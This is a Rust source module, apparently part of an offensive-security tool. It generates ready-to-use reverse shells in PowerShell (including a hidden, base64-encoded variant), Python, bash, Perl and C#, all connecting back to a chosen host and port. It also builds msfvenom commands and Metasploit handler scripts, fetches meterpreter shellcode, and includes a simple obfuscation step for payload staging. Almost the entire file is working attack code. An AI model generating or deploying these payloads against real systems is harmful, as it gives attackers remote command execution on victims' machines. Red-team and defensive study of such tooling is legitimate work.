//! Payload generation: reverse shells and msfvenom shellcode.
//! Ported from the Electron `payload-factory.ts`, minus the Node runtime.

use anyhow::{bail, Context, Result};
use base64::engine::general_purpose::STANDARD;
use base64::Engine as _;
use std::process::Command;

pub const KINDS: &[&str] = &[
    "ps1", "ps1-enc", "python", "bash", "perl", "csharp", "shellcode", "msf", "msf-handler",
];

/// Default msfvenom payload. Metasploit's own naming scheme.
pub const DEFAULT_MSF_PAYLOAD: &str = "windows/x64/meterpreter/reverse_tcp";

/// The host is interpolated into printable msfvenom lines, resource scripts and
/// reverse shells, so it must not be able to break out of its field.
fn check_host(lhost: &str) -> Result<()> {
    let host = lhost.trim();
    if host.is_empty() {
        bail!("lhost is empty");
    }
    let ok = host
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | ':' | '-' | '_' | '[' | ']'));
    if !ok {
        bail!("invalid lhost (hostname or IP only): {lhost:?}");
    }
    Ok(())
}

/// Build the msfvenom invocation from Metasploit's payload/encoder naming.
/// Nothing is executed; the operator runs it where Metasploit lives.
pub fn msfvenom_command(payload: &str, lhost: &str, lport: u16, format: &str, out: &str) -> Result<String> {
    check_host(lhost)?;
    if payload.trim().is_empty() || payload.contains(char::is_whitespace) {
        bail!("invalid msf payload name: {payload:?}");
    }
    if format.trim().is_empty() || format.contains(char::is_whitespace) {
        bail!("invalid format: {format:?}");
    }
    if out.trim().is_empty() || out.contains(char::is_whitespace) {
        bail!("invalid output path (no spaces): {out:?}");
    }
    Ok(format!(
        "msfvenom -p {payload} LHOST={lhost} LPORT={lport} -f {format} -o {out}"
    ))
}

/// `multi/handler` resource script that catches the payload above.
pub fn msf_handler(payload: &str, lhost: &str, lport: u16) -> Result<String> {
    check_host(lhost)?;
    if payload.trim().is_empty() || payload.contains(char::is_whitespace) {
        bail!("invalid msf payload name: {payload:?}");
    }
    Ok(format!(
        "use exploit/multi/handler\n\
set PAYLOAD {payload}\nset LHOST {lhost}\nset LPORT {lport}\n\
set ExitOnSession false\nset AutoRunScript post/multi/manage/shell_to_meterpreter\n\
exploit -j -z\n"
    ))
}

pub fn generate(kind: &str, lhost: &str, lport: u16) -> Result<String> {
    let lhost = lhost.trim();
    check_host(lhost)?;

    let out = match kind {
        "ps1" => ps1_script(lhost, lport),
        "ps1-enc" => {
            let utf16: Vec<u8> = ps1_script(lhost, lport)
                .encode_utf16()
                .flat_map(|u| u.to_le_bytes())
                .collect();
            let b64 = STANDARD.encode(utf16);
            format!("powershell -NoP -NonI -W Hidden -EncodedCommand {b64}")
        }
        "python" => format!(
            "import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);\
s.connect((\"{lhost}\",{lport}));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);\
os.dup2(s.fileno(),2);subprocess.call([\"/bin/sh\",\"-i\"]);"
        ),
        "bash" => format!("bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
        "perl" => format!(
            "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,\
getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){{\
open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}};'"
        ),
        "csharp" => format!(
            r#"using System;
using System.Net.Sockets;
using System.Diagnostics;
using System.Text;

class Program {{
  static void Main() {{
    while (true) {{
      try {{
        using (var client = new TcpClient("{lhost}", {lport}))
        using (var stream = client.GetStream()) {{
          var bytes = new byte[4096];
          while (true) {{
            int i = stream.Read(bytes, 0, bytes.Length);
            string data = Encoding.ASCII.GetString(bytes, 0, i);
            var psi = new ProcessStartInfo("powershell", "-NoP -NonI -W Hidden \"" + data + "\"") {{
              UseShellExecute = false,
              RedirectStandardOutput = true,
              CreateNoWindow = true
            }};
            using (var p = Process.Start(psi)) {{
              p.WaitForExit();
              var output = p.StandardOutput.ReadToEnd();
              var response = Encoding.ASCII.GetBytes(output + "PS> ");
              stream.Write(response, 0, response.Length);
            }}
          }}
        }}
      }} catch {{ }}
      System.Threading.Thread.Sleep(5000);
    }}
  }}
}}"#
        ),
        "shellcode" => return shellcode(lhost, lport),
        "msf" => msfvenom_command(DEFAULT_MSF_PAYLOAD, lhost, lport, "exe", "payload.exe")?,
        "msf-handler" => msf_handler(DEFAULT_MSF_PAYLOAD, lhost, lport)?,
        other => bail!("unknown payload kind: {other} (try: {})", KINDS.join(", ")),
    };
    Ok(out)
}

fn ps1_script(lhost: &str, lport: u16) -> String {
    format!(
        "$client = New-Object System.Net.Sockets.TCPClient('{lhost}',{lport});\
$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{{0}};\
while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){{\
$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);\
$sendback = (iex $data 2>&1 | Out-String );\
$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';\
$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);\
$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()}};$client.Close()"
    )
}

fn shellcode(lhost: &str, lport: u16) -> Result<String> {
    let cmd = if cfg!(windows) {
        Command::new("wsl")
            .args([
                "msfvenom",
                "-p",
                "windows/x64/meterpreter/reverse_tcp",
                &format!("LHOST={lhost}"),
                &format!("LPORT={lport}"),
                "-f",
                "base64",
            ])
            .output()
    } else {
        Command::new("msfvenom")
            .args([
                "-p",
                "windows/x64/meterpreter/reverse_tcp",
                &format!("LHOST={lhost}"),
                &format!("LPORT={lport}"),
                "-f",
                "base64",
            ])
            .output()
    };

    match cmd {
        Ok(o) if o.status.success() => Ok(String::from_utf8_lossy(&o.stdout).trim().to_string()),
        Ok(o) => bail!(
            "msfvenom failed: {}",
            String::from_utf8_lossy(&o.stderr).trim()
        ),
        Err(e) => Err(e).context(
            "msfvenom not found; install Metasploit or run it manually",
        ),
    }
}

pub fn obfuscate(payload: &str, method: &str) -> Result<String> {
    Ok(match method {
        // Staging blob: decode and execute at the target.
        "base64" => STANDARD.encode(payload.as_bytes()),
        "reverse" => payload.chars().rev().collect(),
        other => bail!("unknown obfuscation method: {other} (try: base64, reverse)"),
    })
}
